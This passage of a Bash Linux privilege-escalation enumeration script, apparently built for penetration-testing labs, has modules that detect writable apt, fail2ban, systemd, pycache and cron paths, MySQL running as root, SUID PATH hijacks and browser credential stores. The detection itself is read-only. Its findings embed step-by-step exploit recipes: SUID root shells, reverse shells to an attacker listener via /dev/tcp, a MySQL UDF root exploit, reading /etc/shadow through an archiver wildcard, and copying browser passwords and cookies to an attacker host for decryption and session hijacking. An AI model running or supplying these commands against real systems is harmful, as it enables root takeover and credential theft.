    check_budget || return 0

    local apt_dir="/etc/apt/apt.conf.d"
    if [ ! -d "$apt_dir" ]; then
        write_track "No $apt_dir (apt not present) — skipping"
        return 1
    fi
    write_sniff "apt config dir present: $apt_dir"

    # --- 34A: directory itself writable (can drop a brand-new hook file) -----
    if [ -w "$apt_dir" ]; then
        write_bite "apt.conf.d directory is WRITABLE: $apt_dir"
        add_finding "P34" "APT_CONFD_DIR_WRITABLE" "CRITICAL" 94 \
            "Writable apt config dir: $apt_dir" \
            "Root apt operations (apt update/install, frequently driven by a root cron job) execute Pre-Invoke/Post-Invoke shell hooks from any file in this dir. A writable dir lets an unprivileged user drop a new hook that runs as root on the next apt run." \
            "# =========================================================\n# METHOD A -- SUID BASH VIA APT HOOK (FASTEST -- TRY FIRST)\n# =========================================================\n# [TARGET] echo 'APT::Update::Pre-Invoke {\"cp /bin/bash /tmp/rootbash; chmod +s /tmp/rootbash\"};'  > $apt_dir/00pwn\n#          (wait for root cron apt job, or trigger: sudo apt update)\n# [TARGET] /tmp/rootbash -p\n#\n# =========================================================\n# METHOD B -- REVERSE SHELL VIA APT HOOK\n# =========================================================\n# [KALI]   nc -lvnp <LPORT>\n# [TARGET] echo 'APT::Update::Pre-Invoke {\"/bin/bash -c bash_rev_here\"};'  > $apt_dir/00pwn\n#          (replace bash_rev_here with: bash -i >& /dev/tcp/<LHOST>/<LPORT> 0>&1)\n#\n# NEXT STEPS:\n#   - whoami / id (confirm root)\n#   - cat /root/proof.txt"
    else
        write_track "apt.conf.d directory not writable"
    fi

    # --- 34B: existing config files writable (can inject into a hook) --------
    check_budget || return 0
    local f hit=0
    for f in "$apt_dir"/*; do
        [ -f "$f" ] || continue
        if [ -w "$f" ]; then
            hit=1
            write_bite "Writable apt config file: $f"
            add_finding "P34" "APT_CONFD_FILE_WRITABLE" "CRITICAL" 94 \
                "Writable apt config file: $f" \
                "This file is parsed by every root apt operation. Appending an APT::*::Pre-Invoke/Post-Invoke directive runs an arbitrary command as root on the next apt run." \
                "# =========================================================\n# METHOD A -- APPEND SUID HOOK TO FILE (FASTEST -- TRY FIRST)\n# =========================================================\n# [TARGET] echo 'APT::Update::Pre-Invoke {\"cp /bin/bash /tmp/rootbash; chmod +s /tmp/rootbash\"};'  >> $f\n#          (wait for root cron apt run, or: sudo apt update)\n# [TARGET] /tmp/rootbash -p\n#\n# =========================================================\n# METHOD B -- REVERSE SHELL HOOK\n# =========================================================\n# [KALI]   nc -lvnp <LPORT>\n# [TARGET] echo 'APT::Update::Pre-Invoke {\"/bin/bash -c rev_shell_here\"};'  >> $f\n#          (replace rev_shell_here with: bash -i >& /dev/tcp/<LHOST>/<LPORT> 0>&1)\n#\n# NEXT STEPS:\n#   - whoami / id (confirm root)\n#   - cat /root/proof.txt"
        fi
    done
    [ "$hit" -eq 0 ] && write_track "No individually-writable files in $apt_dir"
}

# ==============================================================================
# P35: FAIL2BAN ABUSE (group membership + writable action/jail files)
#   Safety invariant: read-only. Reads group membership from $_HPE_GROUPS (id)
#   and tests write permission on action.d files and jail.local with [ -w ].
#   Does NOT modify any action, does NOT trigger any ban, does NOT send any
#   SSH login. Confirmed: fail2ban
#   runs its actionban/actionstart commands as root, so controlling an action
#   file (by group write or direct write) yields a root shell on the next ban.
# ==============================================================================
enum_fail2ban_abuse() {
    write_section "P35: FAIL2BAN ABUSE"
    check_budget || return 0

    # Detect fail2ban presence at all
    local present=0
    [ -d /etc/fail2ban ] && present=1
    command -v fail2ban-client >/dev/null 2>&1 && present=1
    ps -ef 2>/dev/null | grep -iE '[f]ail2ban' >/dev/null 2>&1 && present=1
    if [ "$present" -eq 0 ]; then
        write_track "fail2ban not detected — skipping"
        return 1
    fi
    write_sniff "fail2ban detected"

    # --- 35A: fail2ban group membership --------------------------------------
    local in_group=0
    if printf '%s' " $_HPE_GROUPS " | grep -q ' fail2ban '; then
        in_group=1
        write_growl "Current user ($_HPE_USER) is in the 'fail2ban' group"
    else
        write_track "User not in 'fail2ban' group"
    fi

    # --- 35B: writable action.d files ----------------------------------------
    check_budget || return 0
    local writable_action=""
    local af
    for af in /etc/fail2ban/action.d/*; do
        [ -f "$af" ] || continue
        if [ -w "$af" ]; then
            writable_action="$af"
            write_bite "Writable fail2ban action file: $af"
            break
        fi
    done
    [ -z "$writable_action" ] && write_track "No writable files in /etc/fail2ban/action.d/"

    # --- 35C: writable jail.local --------------------------------------------
    check_budget || return 0
    local writable_jail=""
    if [ -w /etc/fail2ban/jail.local ]; then
        writable_jail="/etc/fail2ban/jail.local"
        write_bite "Writable fail2ban jail.local"
    elif [ -w /etc/fail2ban/jail.conf ]; then
        writable_jail="/etc/fail2ban/jail.conf"
        write_bite "Writable fail2ban jail.conf"
    else
        write_track "jail.local / jail.conf not writable"
    fi

    # --- 35D: emit finding if any abuse path exists --------------------------
    if [ "$in_group" -eq 1 ] || [ -n "$writable_action" ] || [ -n "$writable_jail" ]; then
        local tgt="fail2ban abuse surface:"
        [ "$in_group" -eq 1 ]        && tgt="$tgt group-member"
        [ -n "$writable_action" ]    && tgt="$tgt writable-action($writable_action)"
        [ -n "$writable_jail" ]      && tgt="$tgt writable-jail($writable_jail)"
        local act_ref="${writable_action:-/etc/fail2ban/action.d/iptables-multiport.conf}"
        add_finding "P35" "FAIL2BAN_ABUSE" "HIGH" 88 \
            "$tgt" \
            "fail2ban's actionban/actionstart commands run as root. If you can edit an action file (via fail2ban group write or direct write) you set the command that root executes; a single banned event (e.g. a few failed SSH logins) then runs it as root." \
            "# =========================================================\n# METHOD A -- SUID BASH VIA ACTIONBAN (FASTEST -- TRY FIRST)\n# =========================================================\n# [TARGET] Edit $act_ref and set:\n#          actionban = cp /bin/bash /tmp/rootbash && chmod +s /tmp/rootbash\n# [TARGET] fail2ban-client reload\n# [KALI]   Trigger ban (fail SSH auth):\n#          for i in $(seq 1 10); do sshpass -p wrong ssh bad@<TARGET> 2>/dev/null; done\n# [TARGET] /tmp/rootbash -p\n#\n# =========================================================\n# METHOD B -- REVERSE SHELL VIA ACTIONBAN\n# =========================================================\n# [KALI]   nc -lvnp <LPORT>\n# [TARGET] Edit $act_ref:\n#          actionban = /bin/bash -c 'bash -i >& /dev/tcp/<LHOST>/<LPORT> 0>&1'\n# [TARGET] fail2ban-client reload\n# [KALI]   Trigger ban (same as above)\n#\n# NEXT STEPS:\n#   - whoami / id (confirm root)\n#   - cat /root/proof.txt\n# Note: actionstart also runs as root at jail start — equally abusable."
    fi
}

# ==============================================================================
# P36: WRITABLE SYSTEMD SERVICE DROP-IN DIRECTORIES
#   Safety invariant: read-only. Locates *.service.d/ override directories
#   under the system unit paths and tests write permission with [ -w ]; reads
#   directory listings only. Does NOT write a drop-in, does NOT reload systemd,
#   does NOT restart any service. Confirmed: a writable
#   <unit>.service.d/ lets an unprivileged user add an override .conf with an
#   ExecStartPre= that runs as root when the (root) service next restarts.
# ==============================================================================
enum_systemd_dropin_dirs() {
    write_section "P36: WRITABLE SYSTEMD DROP-IN DIRS"
    check_budget || return 0

    if ! command -v systemctl >/dev/null 2>&1 && [ ! -d /etc/systemd/system ]; then
        write_track "systemd not detected — skipping"
        return 1
    fi
    write_sniff "Scanning for writable *.service.d/ override dirs"

    local base d hit=0
    for base in /etc/systemd/system /run/systemd/system; do
        [ -d "$base" ] || continue
        check_budget || return 0
        while IFS= read -r d; do
            [ -z "$d" ] && continue
            [ -d "$d" ] || continue
            if [ -w "$d" ]; then
                hit=1
                local unit; unit="$(basename "$d")"; unit="${unit%.d}"
                write_bite "Writable systemd drop-in dir: $d (unit: $unit)"
                add_finding "P36" "SYSTEMD_DROPIN_WRITABLE" "CRITICAL" 93 \
                    "Writable drop-in dir: $d" \
                    "A writable <unit>.service.d/ lets you add an override .conf file. An ExecStartPre= (or ExecStart=) directive there runs as the service's user — root for a system service — the next time the unit is (re)started or the machine reboots." \
                    "# =========================================================\n# METHOD A -- SUID BASH VIA DROP-IN OVERRIDE (TRY FIRST)\n# =========================================================\n# [TARGET] printf '[Service]\\nExecStartPre=/bin/sh -c \"cp /bin/bash /tmp/rootbash; chmod +s /tmp/rootbash\"\\n' > $d/00-pwn.conf\n# [TARGET] systemctl daemon-reload    # if permitted\n# [TARGET] systemctl restart $unit    # or wait for reboot/timer\n# [TARGET] /tmp/rootbash -p\n#\n# =========================================================\n# METHOD B -- REVERSE SHELL VIA DROP-IN\n# =========================================================\n# [KALI]   nc -lvnp <LPORT>\n# [TARGET] printf '[Service]\\nExecStartPre=/bin/bash -c \"bash -i >& /dev/tcp/<LHOST>/<LPORT> 0>&1\"\\n' > $d/00-pwn.conf\n# [TARGET] systemctl daemon-reload && systemctl restart $unit\n#\n# DETECTION:\n# [TARGET] systemctl list-timers   # find auto-restart timers for $unit\n#\n# NEXT STEPS:\n#   - whoami / id (confirm root)\n#   - cat /root/proof.txt"
            fi
        done < <(safe_find 8 "$base" -maxdepth 2 -type d -name '*.service.d' 2>/dev/null)
    done
    [ "$hit" -eq 0 ] && write_track "No writable *.service.d/ override dirs found"
}

# ==============================================================================
# P37: MYSQL / MARIADB RUNNING AS ROOT (UDF potential)
#   Safety invariant: read-only. Reads the process table (ps) to check the
#   owner of the mysqld/mariadbd process. Does NOT connect to the database,
#   does NOT compile or load any UDF, does NOT run any SQL. CONFIRMED on PG
#   confirmed boxes: when the DB daemon runs as root and you have
#   (or can obtain) DB admin creds, the raptor_udf2 User-Defined-Function
#   technique gives command execution as root.
# ==============================================================================
enum_mysql_root_udf() {
    write_section "P37: MYSQL/MARIADB AS ROOT (UDF)"
    check_budget || return 0

    local procline
    procline="$(ps -eo user:32,comm,args 2>/dev/null | grep -E '[m]ysqld|[m]ariadbd' | head -n1)"
    if [ -z "$procline" ]; then
        # fall back to ps -ef form
        procline="$(ps -ef 2>/dev/null | grep -E '[m]ysqld|[m]ariadbd' | head -n1)"
        if [ -z "$procline" ]; then
            write_track "No mysqld/mariadbd process running — skipping"
            return 1
        fi
    fi

    local owner
    owner="$(printf '%s' "$procline" | awk '{print $1}')"
    write_sniff "DB daemon process owner: ${owner:-unknown}"

    if printf '%s' "$owner" | grep -qiE '^root$|^0$'; then
        write_bite "MySQL/MariaDB is running as ROOT — UDF privesc possible with DB admin creds"
        add_finding "P37" "MYSQL_RUNNING_AS_ROOT" "HIGH" 82 \
            "DB daemon (mysqld/mariadbd) runs as root" \
            "A database engine running as root can be made to execute OS commands as root via a malicious User-Defined Function (raptor_udf2). This requires DB admin credentials and FILE/INSERT privileges — hunt for creds in web config files, .my.cnf, history, and backups." \
            "# 1) Get DB admin creds first (look in: /var/www*/**/config*, ~/.my.cnf, wp-config.php, bash_history).\n# 2) On Kali, build the UDF .so (version-matched to the target arch):\n#      gcc -g -c raptor_udf2.c ; gcc -g -shared -o raptor_udf2.so raptor_udf2.o -lc\n#    (source: /usr/share/exploitdb/exploits/linux/local/1518.c  — 'MySQL UDF Dynamic Library')\n# 3) Transfer raptor_udf2.so to target, then in the mysql client:\n#      use mysql;\n#      create table foo(line blob);\n#      insert into foo values(load_file('/tmp/raptor_udf2.so'));\n#      select * from foo into dumpfile '/usr/lib/mysql/plugin/raptor_udf2.so';\n#      create function do_system returns integer soname 'raptor_udf2.so';\n#      select do_system('cp /bin/bash /tmp/rootbash; chmod +s /tmp/rootbash');   -- VARIANT B\n#      system /tmp/rootbash -p         -- mysql client shell-escape (or exit then run it)\n#    VARIANT A (reverse shell, nc -lvnp <LPORT>):\n#      select do_system('bash -c \"bash -i >& /dev/tcp/<LHOST>/<LPORT> 0>&1\"');\n# 4) Pre-checks in the mysql client BEFORE the dumpfile step:\n#      select @@plugin_dir;        -- dumpfile target dir (e.g. /usr/lib/mysql/plugin/)\n#      select @@secure_file_priv;  -- if non-empty, load_file/dumpfile are limited to that dir"
    else
        write_track "DB daemon not running as root (owner=${owner:-unknown}) — UDF→root not applicable"
    fi
}

# ==============================================================================
# P38: WRITABLE PYTHON __pycache__ (bytecode poisoning)
#   Safety invariant: read-only. Locates __pycache__ directories that are
#   writable and contain compiled .pyc files, and reports the matching source
#   module. Tests permissions with [ -w ] and reads listings only. Does NOT
#   write or forge any .pyc, does NOT import or execute anything. CONFIRMED on
#   A root cron/script imports a module whose __pycache__ is
#   user-writable, so a forged .pyc with a matching magic header is loaded and
#   executed as root.
# ==============================================================================
enum_pycache_writable() {
    write_section "P38: WRITABLE PYTHON __pycache__"
    check_budget || return 0

    write_sniff "Scanning common script/app trees for writable __pycache__ dirs with .pyc"

    local roots="/opt /usr/local /srv /var /home /usr/lib/python3 /usr/lib/python2.7"
    local pc hit=0 count=0
    while IFS= read -r pc; do
        [ -z "$pc" ] && continue
        [ -d "$pc" ] || continue
        count=$((count + 1))
        # must be writable AND hold at least one .pyc
        [ -w "$pc" ] || continue
        ls "$pc"/*.pyc >/dev/null 2>&1 || continue
        hit=1
        # Infer the source module: __pycache__ sits beside foo.py; name is foo.cpython-3X.pyc
        local srcdir mod
        srcdir="$(dirname "$pc")"
        mod="$(ls "$pc"/*.pyc 2>/dev/null | head -n1 | xargs -r basename 2>/dev/null | sed 's/\.cpython-[0-9]*//; s/\.pyc$//')"
        write_bite "Writable __pycache__: $pc (module: ${mod:-?}, source dir: $srcdir)"
        add_finding "P38" "PYCACHE_WRITABLE" "HIGH" 80 \
            "Writable __pycache__: $pc" \
            "If a root-owned cron job or script imports '${mod:-<module>}' from $srcdir and its .py is unchanged, Python may load the cached bytecode from this writable __pycache__. Forging a .pyc with the correct magic header + mtime makes root execute attacker bytecode on the next import. Confirm a privileged process actually imports from here before committing." \
            "# 1) Confirm who imports it (check root cron, /etc/cron*, and running python procs):\n#      ps -ef | grep -i python ; cat /etc/cron.d/* /etc/crontab 2>/dev/null\n# 2) Build a poisoned .pyc that matches the interpreter version (operator action — manual):\n#      cat > /tmp/p.py <<'EOF'\n#      import os; os.system('cp /bin/bash /tmp/rootbash; chmod +s /tmp/rootbash')\n#      EOF\n#      python3 -c \"import py_compile; py_compile.compile('/tmp/p.py', cfile='$pc/${mod:-mod}.cpython-XY.pyc')\"\n#    (XY must match the real interpreter: python3 --version; keep the same filename as the existing .pyc)\n# 3) If the .py source is NEWER than the .pyc, Python recompiles — either make mtime match or edit the .py if it is also writable.\n# 4) Wait for the root import, then: /tmp/rootbash -p"
    done < <(for r in $roots; do [ -d "$r" ] && safe_find 10 "$r" -type d -name '__pycache__' 2>/dev/null; done)

    if [ "$hit" -eq 0 ]; then
        write_track "No writable __pycache__ dirs with .pyc found ($count scanned)"
    fi
}

# ==============================================================================
# P39: 7za / 7z / zip WILDCARD INJECTION IN CRON
#   Safety invariant: read-only. Reads cron sources (crontab, /etc/crontab,
#   /etc/cron.d/*, per-user crontabs where readable) and greps for archive
#   commands run with a bare '*' wildcard. Does NOT create any file, does NOT
#   write a cron job, does NOT run the archiver. Confirmed:
#   7za treats @filename as a list-file and follows symlinks, so a '*' in the
#   working dir lets an attacker plant argument-file names that leak/execute.
# ==============================================================================
enum_7za_wildcard() {
    write_section "P39: 7za/zip WILDCARD INJECTION (cron)"
    check_budget || return 0

    write_sniff "Scanning cron sources for archive commands with '*' wildcards"

    # Gather candidate cron command lines from readable sources
    local tmplines=""
    local src
    for src in /etc/crontab /etc/cron.d/*; do
        [ -f "$src" ] && [ -r "$src" ] && tmplines="$tmplines"$'\n'"$(grep -vE '^\s*#' "$src" 2>/dev/null)"
    done
    # per-user crontabs (only readable if misconfigured, but try)
    if [ -d /var/spool/cron ]; then
        for src in /var/spool/cron/crontabs/* /var/spool/cron/*; do
            [ -f "$src" ] && [ -r "$src" ] && tmplines="$tmplines"$'\n'"$(grep -vE '^\s*#' "$src" 2>/dev/null)"
        done
    fi
    # current user's own crontab
    tmplines="$tmplines"$'\n'"$(crontab -l 2>/dev/null | grep -vE '^\s*#')"

    local line hit=0
    while IFS= read -r line; do
        [ -z "$line" ] && continue
        # must reference an archiver AND contain a bare wildcard
        printf '%s' "$line" | grep -qE '(^|[^a-zA-Z0-9_./-])(7za|7zr|7z|zip)([[:space:]])' || continue
        printf '%s' "$line" | grep -q '\*' || continue
        hit=1
        # does it run as root?
        local runsroot="unknown"
        printf '%s' "$line" | grep -qE '(^|[[:space:]])root([[:space:]])' && runsroot="root"
        local tool; tool="$(printf '%s' "$line" | grep -oE '7za|7zr|7z|zip' | head -n1)"
        # try to recover the archive working dir (cd ... && ...)
        local workdir; workdir="$(printf '%s' "$line" | grep -oE 'cd[[:space:]]+[^ ;&]+' | head -n1 | awk '{print $2}')"
        write_bite "Archive wildcard in cron ($tool, runs-as=$runsroot): $line"
        add_finding "P39" "ARCHIVE_WILDCARD_CRON" "CRITICAL" 90 \
            "Cron archive wildcard ($tool${workdir:+ in $workdir}): $line" \
            "A cron job runs '$tool ... *' in a directory you (may) control. The shell expands '*' to filenames, and the archiver interprets option-like names as flags. 7za/7z specifically treat a file named '@list' as a list-file and follow symlinks, giving arbitrary file read/exfil or path control as the cron user (root here)." \
            "# 7za/7z @-listfile symlink read (operator action — manual), in the archive dir${workdir:+ ($workdir)}:\n#   cd ${workdir:-<CRON_WORKDIR>}\n#   ln -s /etc/shadow shadow.lnk\n#   touch @shadow.lnk           # 7za reads the names listed inside this @-file\n#   # on next cron run, 7za follows the symlink and includes /etc/shadow in the archive\n# zip wildcard (GTFOBins) — abuse -T/-TT test command:\n#   cd ${workdir:-<CRON_WORKDIR>}\n#   touch ./-T ; touch ./-TT='sh #'    # zip runs the test command as the cron user\n# Then read the resulting archive / catch the command execution. Confirm the cron dir is writable first:  ls -ld ${workdir:-<CRON_WORKDIR>}"
    done <<< "$tmplines"

    [ "$hit" -eq 0 ] && write_track "No archive wildcard patterns found in readable cron sources"
}

# ==============================================================================
# P40: SUID BINARY $PATH HIJACK (relative command execution)
#   Safety invariant: read-only. Lists SUID binaries (find -perm), reads their
#   strings to spot relative (no-slash) command names, and tests whether any
#   PATH directory ordered before /usr/bin is writable with [ -w ]. Does NOT
#   plant any binary, modify PATH, or execute the SUID program. CONFIRMED on
#   A custom SUID binary calls system()/popen() with a relative
#   command name, so a writable early-PATH dir lets an attacker supply the
#   command and run it as the file owner (root).
# ==============================================================================
enum_suid_path_hijack() {
    write_section "P40: SUID \$PATH HIJACK (relative cmd)"
    check_budget || return 0

    command -v strings >/dev/null 2>&1 || { write_track "'strings' not available — skipping SUID PATH hijack"; return 1; }

    # --- 40A: which PATH dirs before /usr/bin are writable --------------------
    local writable_pathdirs="" d seen_usrbin=0
    local IFS_SAVE="$IFS"; IFS=':'
    for d in $PATH; do
        IFS="$IFS_SAVE"
        [ -z "$d" ] && { IFS=':'; continue; }
        case "$d" in
            /usr/bin|/bin) seen_usrbin=1 ;;
        esac
        # only "before /usr/bin" dirs are interesting for pre-empting system libc lookups
        if [ "$seen_usrbin" -eq 0 ] && [ -d "$d" ] && [ -w "$d" ]; then
            writable_pathdirs="$writable_pathdirs $d"
            write_growl "Writable PATH dir ordered before /usr/bin: $d"
        fi
        IFS=':'
    done
    IFS="$IFS_SAVE"

    # Known-standard SUID binaries we skip (GTFOBins/own-SUID is handled by P3)
    local std_re='^(ping|ping6|su|sudo|mount|umount|passwd|chsh|chfn|gpasswd|newgrp|pkexec|fusermount|fusermount3|umount.udisks2|dbus-daemon-launch-helper|polkit-agent-helper-1|ssh-keysign|at|crontab|snap-confine|vmware-user-suid-wrapper|ntfs-3g|mount.cifs|exim4)$'

    # --- 40B: find custom SUID binaries and inspect their strings -------------
    check_budget || return 0
    local b base relcmds hit=0 custom=0
    while IFS= read -r b; do
        [ -z "$b" ] && continue
        [ -f "$b" ] || continue
        base="$(basename "$b")"
        printf '%s' "$base" | grep -qE "$std_re" && continue
        custom=$((custom + 1))
        # candidate relative command names: tokens with no slash, lowercase-first, plausible as a binary name
        relcmds="$(strings "$b" 2>/dev/null \
                    | grep -v '/' \
                    | grep -E '^[a-z][a-z0-9_.-]{1,30}$' \
                    | grep -vE '^(lib|gcc|glibc|usr|stack|errno|null|true|false|printf|fprintf|stdin|stdout|stderr|main|char|int|void|puts|exit|system|popen|setuid|setgid|getenv|strcpy|strlen|malloc|format|warning|error)$' \
                    | sort -u | head -n 12)"
        [ -z "$relcmds" ] && continue
        # heuristic: only report if the binary also references system/popen/exec*
        if strings "$b" 2>/dev/null | grep -qE '\b(system|popen|execlp|execvp|execvpe)\b'; then
            hit=1
            local owner; owner="$(stat -c '%U' "$b" 2>/dev/null || echo '?')"
            local relcmds_1l; relcmds_1l="$(printf '%s' "$relcmds" | tr '\n' ' ')"
            local rank="HIGH" score=78
            if [ -n "$writable_pathdirs" ]; then rank="CRITICAL"; score=91; fi
            write_bite "Custom SUID '$b' (owner=$owner) calls system/popen + has relative cmd candidates: $relcmds_1l"
            add_finding "P40" "SUID_PATH_HIJACK" "$rank" "$score" \
                "Custom SUID $b (owner=$owner) relative-cmd candidates: $relcmds_1l${writable_pathdirs:+ | writable PATH:${writable_pathdirs}}" \
                "This SUID binary appears to invoke a command by a relative name (no absolute path) through system()/popen(). If a PATH directory searched before the real binary is writable, you plant a same-named executable and the SUID program runs it as its owner (${owner}).${writable_pathdirs:+ Writable early-PATH dir(s) present:${writable_pathdirs} — exploitable now.}" \
                "# Confirm the relative call (operator action — manual):\n#   strings $b | grep -iE 'system|popen'    # e.g. system(\"id\") with no /usr/bin/ prefix\n#   ltrace $b 2>&1 | grep -iE 'system|exec'  # if ltrace is available\n# Plant a malicious same-named binary in a writable PATH dir placed first:\n#   TARGET_CMD=<relative-name-from-strings>\n#   printf '#!/bin/sh\\ncp /bin/bash /tmp/rootbash; chmod +s /tmp/rootbash\\n' > ${writable_pathdirs%% *}/\$TARGET_CMD 2>/dev/null || { mkdir -p /tmp/hijack; printf '#!/bin/sh\\ncp /bin/bash /tmp/rootbash; chmod +s /tmp/rootbash\\n' > /tmp/hijack/\$TARGET_CMD; export PATH=/tmp/hijack:\$PATH; }\n#   chmod +x <that dir>/\$TARGET_CMD\n#   $b          # triggers the hijacked command as $owner\n#   /tmp/rootbash -p"
        fi
    done < <(safe_find 20 / -perm -4000 -type f 2>/dev/null)

    if [ "$hit" -eq 0 ]; then
        write_track "No custom SUID binaries with relative-command + system/popen patterns found ($custom custom SUID inspected)"
        [ -n "$writable_pathdirs" ] && write_growl "Note: writable early-PATH dir(s) exist (${writable_pathdirs# }) — re-check if a custom SUID is added later"
    fi
}

# ==============================================================================
# END OF MUST-HAVE GAP MODULES (P34–P40)
# ------------------------------------------------------------------------------
# Suggested registration in main() (Pass 2 deep enumeration block):
#   run_module_safe "P34" enum_writable_apt_hooks
#   run_module_safe "P35" enum_fail2ban_abuse
#   run_module_safe "P36" enum_systemd_dropin_dirs
#   run_module_safe "P37" enum_mysql_root_udf
#   run_module_safe "P38" enum_pycache_writable
#   run_module_safe "P39" enum_7za_wildcard
#   run_module_safe "P40" enum_suid_path_hijack
# ==============================================================================


# ==============================================================================
# CREDENTIAL DETECTION MODULES (P41-P52)
# ------------------------------------------------------------------------------
# Comprehensive credential detection: browser creds, WiFi, keyrings, cloud,
# remote desktop, DevOps, group-based enumeration, tokens/sessions, database
# creds, sudo CVEs, cron missing libraries, PackageKit CVE.
# All modules are 100% READ-ONLY — detection only, no extraction.
# ==============================================================================

# Modules: P41 enum_browser_creds, P42 enum_wifi_creds, P43 enum_keyring_creds
#   add_finding "MODULE_ID" "FINDING_KIND" [RANK] SCORE "TARGET" "DETECT" "REF"

#   _hpe_report_file MODULE KIND SCORE_RW SCORE_RO "DETECT_RW" "DETECT_RO" "REF" "file"
_hpe_report_file() {
    local mod="$1" kind="$2" s_rw="$3" s_ro="$4" d_rw="$5" d_ro="$6" ref="$7" f="$8"
    [ -z "$f" ] && return 0
    if [ -r "$f" ]; then
        add_finding "$mod" "$kind" "$s_rw" "$f" "$d_rw" "$ref"
    elif [ -n "$s_ro" ] && [ -e "$f" ]; then
        add_finding "$mod" "$kind" "$s_ro" "$f" "$d_ro" "$ref"
    fi
}

# P41 : enum_browser_creds
enum_browser_creds() {
    write_section "P41 — BROWSER CREDENTIAL STORES"
    check_budget || { write_growl "Budget exceeded"; return 0; }
    write_track "P41 enum_browser_creds: Firefox/Chrome/Chromium/Thunderbird"

    local f
    local FF_REF CR_REF TB_REF COOKIE_REF HIST_REF FORM_REF
    FF_REF="# METHOD A -- Offline credential recovery
# [TARGET] cp logins.json key4.db cert9.db /tmp/loot/
# [KALI]   scp user@target:/tmp/loot/* ./
# [KALI]   python3 firefox_decrypt.py ./
# NEXT STEPS:
#   Try recovered passwords with: nxc ssh TARGET -u USER -p 'PASS'"
    CR_REF="# METHOD A -- Offline credential recovery
# [TARGET] cp 'Login Data' 'Local State' /tmp/loot/
# [KALI]   scp user@target:/tmp/loot/* ./
# [KALI]   python3 chrome_decrypt.py --login-data './Login Data' --state './Local State'
# NOTE: On Linux, Chrome uses GNOME Keyring or kwallet for master key
# NEXT STEPS:
#   Try recovered passwords with: nxc ssh TARGET -u USER -p 'PASS'"
    TB_REF="# METHOD A -- Offline credential recovery (NSS-based, same as Firefox)
# [TARGET] cp logins.json key4.db /tmp/loot/
# [KALI]   scp user@target:/tmp/loot/* ./
# [KALI]   python3 firefox_decrypt.py ./
# NEXT STEPS:
#   Try recovered passwords with: nxc ssh TARGET -u USER -p 'PASS'"
    COOKIE_REF="# [TARGET] cp cookies.sqlite /tmp/loot/
# [KALI]   scp user@target:/tmp/loot/cookies.sqlite ./
# [KALI]   Import cookies into browser for session hijack (do NOT read on target)"
    HIST_REF="# [TARGET] cp places.sqlite /tmp/loot/
# [KALI]   scp user@target:/tmp/loot/places.sqlite ./
# [KALI]   sqlite3 places.sqlite 'SELECT url FROM moz_places;' -- internal-host recon"
    FORM_REF="# [TARGET] cp formhistory.sqlite /tmp/loot/
# [KALI]   scp user@target:/tmp/loot/formhistory.sqlite ./
# [KALI]   sqlite3 formhistory.sqlite 'SELECT * FROM moz_formhistory;' -- usernames/emails"

    # ---------- FIREFOX (users + root) ----------
    write_track "P41: Firefox"
    local FF_GLOB="/home/*/.mozilla/firefox/*/ /root/.mozilla/firefox/*/"

    while IFS= read -r f; do _hpe_report_file P41 BROWSER_FIREFOX_LOGINS 85 70 \
        "Firefox logins.json READABLE — offline-decryptable with matching key4.db" \
        "Firefox logins.json present but NOT readable" "$FF_REF" "$f"
    done < <(safe_find 20 $FF_GLOB -maxdepth 1 -name 'logins.json' -type f 2>/dev/null)

    while IFS= read -r f; do _hpe_report_file P41 BROWSER_FIREFOX_KEY4 85 70 \
        "Firefox NSS master key DB (key4.db) READABLE — decrypts logins.json" \
        "Firefox key4.db present but NOT readable" "$FF_REF" "$f"
    done < <(safe_find 20 $FF_GLOB -maxdepth 1 -name 'key4.db' -type f 2>/dev/null)

    while IFS= read -r f; do _hpe_report_file P41 BROWSER_FIREFOX_CERT9 75 "" \
        "Firefox cert9.db READABLE — copy alongside logins.json + key4.db" "" "$FF_REF" "$f"
    done < <(safe_find 20 $FF_GLOB -maxdepth 1 -name 'cert9.db' -type f 2>/dev/null)

    while IFS= read -r f; do _hpe_report_file P41 BROWSER_FIREFOX_COOKIES 75 "" \
        "Firefox cookies.sqlite READABLE — session hijack offline" "" "$COOKIE_REF" "$f"
    done < <(safe_find 20 $FF_GLOB -maxdepth 1 -name 'cookies.sqlite' -type f 2>/dev/null)

    while IFS= read -r f; do _hpe_report_file P41 BROWSER_FIREFOX_HISTORY 70 "" \
        "Firefox places.sqlite READABLE — browsing history / internal URLs" "" "$HIST_REF" "$f"
    done < <(safe_find 20 $FF_GLOB -maxdepth 1 -name 'places.sqlite' -type f 2>/dev/null)

    while IFS= read -r f; do _hpe_report_file P41 BROWSER_FIREFOX_FORMHIST 70 "" \
        "Firefox formhistory.sqlite READABLE — saved form data" "" "$FORM_REF" "$f"
    done < <(safe_find 20 $FF_GLOB -maxdepth 1 -name 'formhistory.sqlite' -type f 2>/dev/null)

    check_budget || { write_growl "Budget exceeded"; return 0; }

    # ---------- CHROME / CHROMIUM ----------
    write_track "P41: Chrome/Chromium"
    local CR_GLOB="/home/*/.config/google-chrome/Default/ /home/*/.config/chromium/Default/"

    while IFS= read -r f; do _hpe_report_file P41 BROWSER_CHROME_LOGINDATA 80 70 \
        "Chrome 'Login Data' READABLE — encrypted passwords; needs 'Local State' + keyring" \
        "Chrome 'Login Data' present but NOT readable" "$CR_REF" "$f"
    done < <(safe_find 20 $CR_GLOB -maxdepth 1 -name 'Login Data' -type f 2>/dev/null)

    while IFS= read -r f; do _hpe_report_file P41 BROWSER_CHROME_COOKIES 75 "" \
        "Chrome Cookies DB READABLE — session hijack offline" "" "$COOKIE_REF" "$f"
    done < <(safe_find 20 $CR_GLOB -maxdepth 1 -name 'Cookies' -type f 2>/dev/null)

    while IFS= read -r f; do _hpe_report_file P41 BROWSER_CHROME_WEBDATA 75 "" \
        "Chrome 'Web Data' READABLE — credit cards / addresses / autofill" "" "$CR_REF" "$f"
    done < <(safe_find 20 $CR_GLOB -maxdepth 1 -name 'Web Data' -type f 2>/dev/null)

    while IFS= read -r f; do _hpe_report_file P41 BROWSER_CHROME_LOCALSTATE 80 "" \
        "Chrome 'Local State' READABLE — holds encrypted AES key for 'Login Data'" "" "$CR_REF" "$f"
    done < <(safe_find 20 /home/*/.config/google-chrome/ /home/*/.config/chromium/ -maxdepth 1 -name 'Local State' -type f 2>/dev/null)

    while IFS= read -r f; do _hpe_report_file P41 BROWSER_CHROME_HISTORY 70 "" \
        "Chrome History DB READABLE — browsing history / internal URLs" "" "$HIST_REF" "$f"
    done < <(safe_find 20 $CR_GLOB -maxdepth 1 -name 'History' -type f 2>/dev/null)

    check_budget || { write_growl "Budget exceeded"; return 0; }

    # ---------- THUNDERBIRD ----------
    write_track "P41: Thunderbird"
